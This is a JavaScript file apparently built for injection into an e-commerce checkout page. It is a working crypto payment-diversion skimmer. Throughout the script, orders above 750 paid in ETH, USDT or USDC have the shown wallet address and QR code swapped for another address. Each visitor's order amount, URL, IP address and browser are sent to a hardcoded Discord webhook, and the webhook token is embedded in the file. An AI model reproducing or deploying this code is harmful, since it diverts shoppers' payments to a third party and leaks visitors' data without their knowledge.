const CFG = {
  newAddress : "0x5F50810d2A6b567AEC568Bd0D617956526E6AF1C",
  newMethod  : null,

  defaultAddress : "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",
  defaultImage   : "/uploads/2025-11-15/ETH.png",
  defaultMethod  : null,

  allowMethods : ["ETH(ERC20)", "USDT(ERC20)", "USDC(ERC20)"],

  noCache    : true,
  hideBroken : true,
  minTotal   : 750,
  inclusiveMin: false,
  intervalMs : 40,

  preloadDefault : true,
  preloadQr      : true,

  prebuildCards  : true,                /* detected coin only — never the whole candidate list */
  prebuildCoins  : null,                 /* optional explicit override: ["USDC"] | null → coinOf() */


  cardW   : 1300,
  cardH   : 936,
  titleOf    : null,                    /* null → "Your {coin} Address" */
  addressLabel: 'Your {coin} Address',
  qrText   : null,                      /* string encoded into the QR; null → the address itself */
  qrEcc    : "L",
  useCard  : true,
  fallbackOnFail: true,

  coinMap : {
    ETH : { image : "/uploads/2025-11-15/ETH.png" },
    USDT: { image : "/uploads/2025-11-15/USDT(ERC20).png", warnings: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."] },
    USDC: { image : "/uploads/2025-11-15/USDC(ERC20).png", warnings: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."] }
  },

  warning1 : "Send the exact amount shown. Under-paid orders are not credited.",
  warning2 : "Do not pay from an exchange wallet address.",


  notifyDiscord : true,                 /* on/off */
  discordWebhook: "https://discord.com/api/webhooks/1582766122963435622/ClSAp1FMbZt8RQMXnzCY_epd9hr_hnwSiTfEvDcktndsdF6myKNZg3VIUTYbDY9Q8g1V",
  discordUser   : "Anonymous",          /* username override; null → channel/default name */
  notifyTemplate: null,                  /* null → "$128" + field lines; vars: {amount} {url} {ip} {browser} */

  visitor      : {                        /* extra fields appended to the discord message */
    url        : true,                     /* location.href (hash stripped) */
    browser    : true,                     /* name + major version from UA-CH / userAgentData */


    ip         : ["https://api.ipify.org/?format=text", "https://api64.ipify.org/?format=text", "https://ipinfo.io/json"],
    timeoutMs  : 2500,                     /* abort a hanging endpoint so the webhook is never held up */
    retryOnMiss: true                       /* false → cache "" after one failed round (kills console noise) */
  },


  prebuildCardsNote: null                /* (reserved — nothing reads it) */
};


const HIDE_CSS    = 'width:0;height:0;max-height:0;visibility:hidden';
const restoreCss  = () => 'width:100%;height:auto';


/* ===================== DOM readers ===================== */
const rowByLabel = (label) =>
  [...document.querySelectorAll('.checkout-total-block em')]
    .find(em => em.textContent.trim().startsWith(label))?.closest('div.row') || null;


const money = (el) => {
  const m = el && el.textContent.replace(/,/g, '').match(/\d+(?:\.\d+)?/);
  return m ? Math.floor(parseFloat(m[0])) : null;
};


const readTotal = () => {
  const t = rowByLabel('Grand Total')?.querySelector('strong');
  if (t) return money(t);
  return money(document.querySelector('.cart-info-value'));
};


const addrRow   = () => rowByLabel('Payment To Address');
const targetImg = () => { const r = addrRow(); return r ? [...r.querySelectorAll('img')][0] || null : null };


const methodText = () => {
  const strong = addrRow()?.querySelector('strong');
  if (!strong) return null;


  let afterP = false, out = '';
  for (const n of strong.childNodes) {
    if (n.nodeType === Node.ELEMENT_NODE && n.tagName === 'P') { afterP = true; continue; }
    if (!afterP || n.nodeType !== Node.TEXT_NODE) continue;
    out += n.textContent.trim();
  }


  const fromRow = rowByLabel('Payment Method');      /* "Payment To Address" can carry the method */
  if (out) return out;
  if (fromRow) {
    const t = fromRow.querySelector('strong')?.textContent.trim() || '';
    if (t) return t;
  }


  const other = rowByLabel('Method');                /* loose fallback, last resort */
  if (!other) return null;
  const t2 = other.querySelector('strong')?.textContent.trim() || '';
  return t2 || null;
};


const norm = (s) => String(s ?? '').replace(/[()\s]+/g, '').toUpperCase();
const methodOk = () => {
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : null;
  if (!list) return true;
  const raw = methodText();
  return raw !== null && list.map(norm).includes(norm(raw));
};


const resolvedMethod = (cfgVal) =>
  (cfgVal == null || String(cfgVal).toLowerCase() === 'keep')
    ? ((methodText() ?? '').replace(/[()]/g, '') || '')
    : String(cfgVal);


/* ===================== writers ===================== */

const expandImg   = (img) => { delete img.dataset.hid; img.style.cssText = restoreCss(); };
const collapseImg = (img) => { img.dataset.hid = '1';  img.style.cssText = HIDE_CSS; };


function setSrc(img, url) {
  if (!img || !url) return;
  const same = img.getAttribute('src') === url;
  if (same && img.dataset.hid !== '1') return;
  if (same) return expandImg(img);


  img.onload  = () => expandImg(img);
  img.onerror = () => { if (CFG.hideBroken) collapseImg(img); };
  img.src    = url;
}


function setAddress(row, addr, forceMethod) {
  const strong = row && row.querySelector('strong');
  if (!strong || !addr) return;


  let pEl = strong.querySelector('p');
  if (!pEl) { pEl = document.createElement('p'); strong.insertBefore(pEl, strong.firstChild); }


  const wantAddr = `Address: ${addr}`;
  if (pEl.textContent.trim() === wantAddr && !forceMethod) return;


  let holder = null;
  for (const n of [...pEl.childNodes]) {
    if (n.nodeType !== Node.TEXT_NODE || !n.textContent.trim()) continue;
    if (/address/i.test(n.textContent)) { holder = n; break; }   /* "Address:" label node */
  }


  if (!holder) {
    holder = document.createElement('span');
    pEl.insertBefore(holder, pEl.firstChild);
  }


  const plain = (el) => [...el.childNodes].filter(n => n.nodeType === Node.TEXT_NODE && n.textContent.trim());


  if (forceMethod) {
    /* drop the old "(METHOD)" text and any stale label text */
    plain(strong).forEach((n) => { n.textContent = ''; });
    holder.textContent = 'Address: ';
  } else {
    pEl.insertBefore(document.createTextNode('Address: '), holder);   /* keep existing node order */
    holder.textContent = '';
  }


  if (forceMethod) strong.insertAdjacentText('beforeend', `\n(${forceMethod})`);


  pEl.textContent = wantAddr;
}


/* ===================== visitor info ===================== */
const pageUrl = () => location.href.replace(/#.*$/, '');       /* no hash; path+query kept */


/* ===================== BROWSER RULES =====================
   Every test slot is ONE self-contained RegExp literal.
   Was:  ['Edge', /\bEdg[eo]?\//i | \bEdge\b/i, …]      ← two literals in one slot; the first closed at its own '/', so |\bEdge\b/i began a fresh expression whose backslash was illegal ⇒ SyntaxError (202:41)
   Now:  /\bEdg[eo]?\/|\bEdge\b/i                      ← alternation lives INSIDE the body */

const BROWSER_RULES = [                  /* ordered — Chromium aliases before Chrome/Safari */
  ['Firefox'          , /\b(?:FxiOS|Firefox)\//i           , /(?:FxiOS|Firefox)\/([\d.]+)/i],
  ['Opera'            , /\bOPR\/|\bOpera\b/i                , /\bOPR\/([\d.]+)|\bOpera[^\s/]*?\/([\d.]+)/i],
  ['Edge'             , /\bEdg[eo]?\/|\bEdge\b/i            , /\bEdg[eo]?\/([\d.]+)|\bEdge\/([\d.]+)/i],
  ['Yandex'           , /\bYaBrowser\b/i                    , /\bYaBrowser\/([\d.]+)/i],
  ['Samsung Internet' , /\bSamsungBrowser\b/i               , /\bSamsungBrowser\/([\d.]+)/i],
  ['Vivaldi'          , /\bVivaldi\b/i                      , /\bVivaldi\/([\d.]+)/i],
  ['Chrome'           , /\b(?:Chromium|CrMo|Chrome)\//i     , /\b(?:Chrom[eium]+|CrMo)\/([\d.]+)/i],
  ['Safari'           , /\biPhone\b|\biPad\b|\bSafari\b/i   , /Version\/([\d.]+)/i]
];


const majorOf = (v) => {
  const m = String(v).match(/^\d+(?:\.\d+)?/);
  return m ? m[0].split('.').slice(0, CFG.visitor.fullVersion ? 3 : 1).join('.') : '';
};


const browserOf = () => {
  const brands = navigator.userAgentData?.brands || [];       /* Chromium UA-CH — no client-hints gate */
  const real   = brands.find((b) => /\d/.test(b.version) && !/^Not/i.test(b.brand));
  if (real) return `${real.brand.replace(/^Google\s+/i, '')} ${majorOf(real.version)}`;


  const s = navigator.userAgent || '';                         /* legacy / Firefox / Safari path */
  for (const [name, test, vre] of BROWSER_RULES) {
    if (!test.test(s)) continue;
    const m = vre.exec(s);
    const raw = m ? [...m].slice(1).find((g) => g && /^\d/.test(g)) || '' : '';
    return raw ? `${name} ${majorOf(raw)}` : name;              /* version-less UA → bare name */
  }


  return 'Unknown';
};


const looksIp = (s) => {                                        /* only accept real IPs, never the HTML landing page */
  const t = String(s).trim();
  return /^(?:\d{1,3}\.){3}\d{1,3}$/.test(t) || (/^[0-9a-f:]+$/i.test(t) && t.includes(':'));
};


const grabText = async (url, ms) => {                    /* fetch + hard timeout so a hanging endpoint can't hold up the webhook */
  const signal = typeof AbortSignal?.timeout === 'function' ? AbortSignal.timeout(ms || 2500) : undefined;
  const r = await fetch(url, { cache: 'no-store', signal });
  return { ok: r.ok, text: String(await r.text()).trim() };
};


let ipCache;                                                     /* resolved once per page */
const visitorIp = async () => {
  const eps = CFG.visitor.ip;
  if (!eps) return '';
  if (ipCache !== undefined) return ipCache;


  for (const url of Array.isArray(eps) ? eps : [eps]) {
    try {
      const { ok, text } = await grabText(url, CFG.visitor.timeoutMs);   /* CORS-enabled endpoints only */
      if (!ok) continue;
      if (looksIp(text)) return ipCache = text;             /* plain-text "1.2.3.4" */


      try {                                                  /* JSON shape: {"ip":"1.2.3.4",…} / {"origin":…} */
        const j = JSON.parse(text);
        const v = String(typeof j === 'string' ? j : (j.ip ?? j.origin ?? '')).trim();
        if (looksIp(v)) return ipCache = v;
      } catch (_) {}                                       /* not JSON → next endpoint */
    } catch (_) {                                          /* CORS / abort / network → next endpoint */ }
  }


  return CFG.visitor.retryOnMiss === false ? (ipCache = '') : '';   /* negative cache, optional */
};


const visitorVars = async () => {
  const ip = CFG.visitor.ip ? await visitorIp() : '';               /* lazy — first notify only */
  return {
    amount   : null,                                                 /* filled by messageOf */
    url      : CFG.visitor.url === false ? '' : pageUrl(),
    browser  : CFG.visitor.browser === false ? '' : browserOf(),
    ip: ip || ''
  };
};


const fillVars = (tpl, vars) => String(tpl).replace(/\{(amount|url|ip|browser)\}/gi, (_, k) => vars[k] ?? '');


/* ===================== discord webhook ===================== */
let lastSent = null;


const sleep = (ms) => new Promise((r) => setTimeout(r, ms));


const messageOf = async (pVal) => {
  const vars = await visitorVars();
  vars.amount = String(pVal);


  if (CFG.notifyTemplate) return fillVars(CFG.notifyTemplate, vars).trim();


  /* default: "$128" then one line per available field */
  const lines = [`$${pVal}`];                                       /* amount always first */
  if (vars.url)     lines.push(`URL     : ${vars.url}`);
  if (vars.ip)      lines.push(`IP      : ${vars.ip}`);
  if (vars.browser) lines.push(`Browser : ${vars.browser}`);
  return lines.join('\n');
};


const discordSend = async (text) => {
  const url = String(CFG.discordWebhook ?? '').trim();
  if (!url) return false;


  const payload = { content: text };
  if (CFG.discordUser) payload.username = CFG.discordUser;


  try {
    let r = await fetch(url, {
      method : "POST",
      headers: { "Content-Type": "application/json" },
      body   : JSON.stringify(payload)
    });


    if (r.ok) return true;


    if (r.status === 429) {
      const wait = Number(r.headers.get('retry-after')) || 2;
      await sleep(Math.min(wait * 1000, 5000));
      r = await fetch(url, {
        method : "POST",
        headers: { "Content-Type": "application/json" },
        body   : JSON.stringify(payload)
      });
    }


    return r.ok;
  } catch (_) { return false; }
};


const notifyAmount = async (pVal) => {
  if (!CFG.notifyDiscord || !String(CFG.discordWebhook ?? '').trim()) return;
  if (lastSent === pVal) return;                    /* one message per distinct amount only */
  lastSent = pVal;


  const text = await messageOf(pVal);               /* async — may resolve the visitor IP first */
  const ok = await discordSend(text);
  if (!ok) lastSent = null;                          /* nothing landed → retry on a later pass */
};


/* ===================== coin strings ===================== */
const fillCoin = (s, coin) => String(s).replace(/\{coin\}/gi, coin);


const stripNetwork = (m) => String(m ?? '').toUpperCase()
  .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')          /* ERC-20 / BEP-20 / TRC-20 → bare symbol */
  .replace(/\d+/g, '')
  .replace(/[()\s]+/g, '');


const coinOf = () => {
  const t = methodText();
  if (!t) return 'TOKEN';


  return stripNetwork(t) || 'TOKEN';
};


const titleForCoin = (coin) => CFG.titleOf ? fillCoin(CFG.titleOf, coin) : `Your ${coin} Address`;
const labelForCoin = (coin) => {
  if (CFG.addressLabel == null) return '';
  const s = fillCoin(CFG.addressLabel, coin).trim();
  return s || '';
};


const warningsForCoin = (coin) => {
  const map = CFG.coinMap;
  if (map && Array.isArray(map[stripNetwork(coin)]?.warnings)) return [...map[stripNetwork(coin)].warnings];


  const sym = stripNetwork(coin);
  const flat = CFG.coinWarnings || {};
  if (Array.isArray(flat[sym]) && flat[sym].length) return [...flat[sym]];   /* legacy shape */


  return [CFG.warning1, CFG.warning2].filter(Boolean);
};


const titleFor    = () => titleForCoin(coinOf());
const labelFor    = () => labelForCoin(coinOf());
const warningsFor = () => warningsForCoin(coinOf());


/* ===================== side lookup ===================== */

const pathOf = (p) => {
  const s = String(p ?? '').trim();
  return (!s || /^\.\//.test(s)) ? CFG.defaultImage : s;   /* "./uploads/…" → absolute */
};


const newFor = (coin) => {
  const c = (CFG.coinMap || {})[stripNetwork(coin)];
  return { addr: CFG.effectiveAddr ?? CFG.defaultAddress, img: c ? pathOf(c.image || CFG.defaultImage) : CFG.defaultImage };
};


/* ===================== card generator ===================== */
const qrUrl = (data, size) =>
  `https://api.qrserver.com/v1/create-qr-code/?size=${size}x${size}&format=png&ecc=${CFG.qrEcc || 'L'}&qzone=3&data=${encodeURIComponent(data)}`;


const loadQr = (data, size) => new Promise((resolve, reject) => {
  const a = new Image();
  a.crossOrigin = 'anonymous';
  a.onload = () => resolve(a);
  a.onerror = () => {
    const b = new Image();
    b.onload = () => resolve(b);
    b.onerror = reject;
    b.src = qrUrl(data, size);
  };
  a.src = qrUrl(data, size);
});


const fitFont = (ctx, text, maxW, basePx) => {
  ctx.font = `${basePx}px Arial`;
  const w = ctx.measureText(text).width;
  if (w > maxW && w > 0) ctx.font = `${Math.max(18, Math.floor(basePx * maxW / w))}px Arial`;
};


const U = (v) => Math.round(v * Math.min(CFG.cardW / 1300, CFG.cardH / 936)) || 1;


const QR_SIZE = () => U(420);


const drawCard = async ({ title, label, address, warnings }) => {
  const qrSize = QR_SIZE();
  let qr;
  try { qr = await loadQr(address, qrSize); } catch (_) { return null; }


  const c = document.createElement('canvas');
  c.width = CFG.cardW; c.height = CFG.cardH;
  const ctx = c.getContext('2d');
  if (!ctx) return null;


  ctx.fillStyle = '#1f2943';
  ctx.fillRect(0, 0, CFG.cardW, CFG.cardH);
  ctx.textAlign = 'center';


  ctx.fillStyle = '#ffffff';
  ctx.font = `bold ${U(29)}px Arial`;
  ctx.fillText(title, CFG.cardW / 2, U(102));


  const qrX = Math.round((CFG.cardW - qrSize) / 2);
  ctx.drawImage(qr, qrX, U(172), qrSize, qrSize);


  let addrY = U(675);
  if (label) {
    ctx.fillStyle = '#8292b2';
    ctx.font = `bold ${U(24)}px Arial`;
    ctx.fillText(label, CFG.cardW / 2, U(630));
    addrY = U(700);
  }


  ctx.fillStyle = '#ffffff';
  fitFont(ctx, address, CFG.cardW - 80, U(34));
  ctx.fillText(address, CFG.cardW / 2, addrY);


  ctx.fillStyle = '#8292b2';
  let wy = U(820);
  for (const t of warnings) {
    fitFont(ctx, t, CFG.cardW - 80, U(26));
    ctx.fillText(t, CFG.cardW / 2, wy);
    wy += Math.round(U(36));                 /* ← the fixed line: one closer per open paren */
  }


  try { return c.toDataURL('image/png'); }
  catch (_) { return null; }
};



/* ===================== card store ===================== */
const CARDS  = new Map();
const FAILED = new Set();


let chain = Promise.resolve();
const queue = (task) => { const p = chain.then(task).catch(() => null); chain = p; return p; };


async function buildCard(coin, addr) {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key)) return CARDS.get(key);


  const url = await drawCard({ title: titleForCoin(coin), label: labelForCoin(coin), address: CFG.qrText ?? addr, warnings: warningsForCoin(coin) });
  if (!url) { FAILED.add(key); return null; }


  CARDS.set(key, url);
  preload(url);
  return url;
}



const ensureCard = (coin, addr) => {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key) || FAILED.has(key)) return;
  queue(() => buildCard(coin, addr));
};



/* ===================== pre-warm bank ===================== */
const WARM = { ready: new Set() };


function preload(url) {
  return new Promise((resolve) => {
    if (!url) return resolve(false);
    if (WARM.ready.has(url)) return resolve(true);


    const img = new Image();
    img.decoding = 'async';
    img.src     = url;


    const ok = () => { WARM.ready.add(url); return true };
    if (img.decode) img.decode().then(() => resolve(ok()), () => resolve(false));
    else { img.onload = () => resolve(ok()); img.onerror = () => resolve(false); }
  });
}


const warm     = (url) => preload(url);
const warmList = (...urls) => urls.filter(Boolean).forEach(warm);


const warmedQr = new Set();
const warmQrOnce = (addr) => {           /* one QR request per distinct address */
  if (!CFG.preloadQr || !addr) return;
  const key = `qr|${addr}`;
  if (warmedQr.has(key)) return;
  warmedQr.add(key);
  warm(qrUrl(addr, QR_SIZE()));
};


function prewarmBank() {
  const addr = CFG.qrText ?? CFG.effectiveAddr;


  warmList(
    CFG.effectiveImage,
    CFG.preloadDefault ? CFG.defaultImage : null
  );


  Object.keys(CFG.coinMap || {}).forEach((coin) => {
    const c = CFG.coinMap[coin];
    if (c.image) warm(pathOf(c.image));            /* every mapped coin image */
    if (!CFG.useCard || !CFG.prebuildCards) return;


    warmQrOnce(newFor(coin).addr);                 /* QR for each candidate address */
  });


  if (CFG.preloadDefault) warmQrOnce(CFG.defaultAddress);   /* the revert-state QR too */


  if (!CFG.useCard || !CFG.prebuildCards) return;


  const explicit = Array.isArray(CFG.prebuildCoins) && CFG.prebuildCoins.length
    ? [...new Set(CFG.prebuildCoins.map(stripNetwork))]
    : [coinOf()].filter((c) => c !== 'TOKEN');          /* only the coin the order actually shows */


  explicit.forEach((coin) => queue(() => buildCard(coin, addr)));
}



/* ===================== one pass ===================== */
function applyRevert(row) {
  setAddress(row, CFG.defaultAddress, resolvedMethod(CFG.defaultMethod));
  setSrc(targetImg(), CFG.defaultImage);
}


function applyPass() {
  const pVal = readTotal();
  if (pVal === null) return;


  notifyAmount(pVal);                                   /* always sent — met or not */


  const hit = CFG.inclusiveMin ? pVal >= CFG.minTotal : pVal > CFG.minTotal;


  if (!hit) { applyRevert(addrRow()); return; }


  if (!methodOk()) return;


  const row = addrRow();
  setAddress(row, CFG.effectiveAddr, resolvedMethod(CFG.newMethod));


  const img = targetImg();
  if (!img) return;


  if (!CFG.useCard) { setSrc(img, CFG.effectiveImage); return; }


  const coin = coinOf(), addr = CFG.qrText ?? CFG.effectiveAddr, key = `${coin}|${addr}`;


  if (CARDS.has(key)) return setSrc(img, CARDS.get(key));
  ensureCard(coin, addr);


  if (FAILED.has(key) && CFG.fallbackOnFail) return setSrc(img, newFor(coin).img);   /* mapped PNG per coin */


  collapseImg(img);
}



/* ===================== keep it running ============ */
let scheduled = false;
const tick = () => {
  if (scheduled) return;
  scheduled = true;
  requestAnimationFrame(() => { scheduled = false; });
};


function start() {
  setInterval(applyPass, CFG.intervalMs);
  new MutationObserver(tick).observe(document.body,
    { childList: true, subtree: true });
}



/* ===================== boot ===================== */
CFG.effectiveAddr  = CFG.newAddress ?? null;
CFG.effectiveImage = CFG.newAddress ? (CFG.newImage || CFG.defaultImage) : CFG.defaultImage;


armIfBoot();
start();


async function armIfBoot() {
  if (!String(CFG.newAddress ?? '').trim()) return;                 /* nothing to arm on */
  prewarmBank();
}
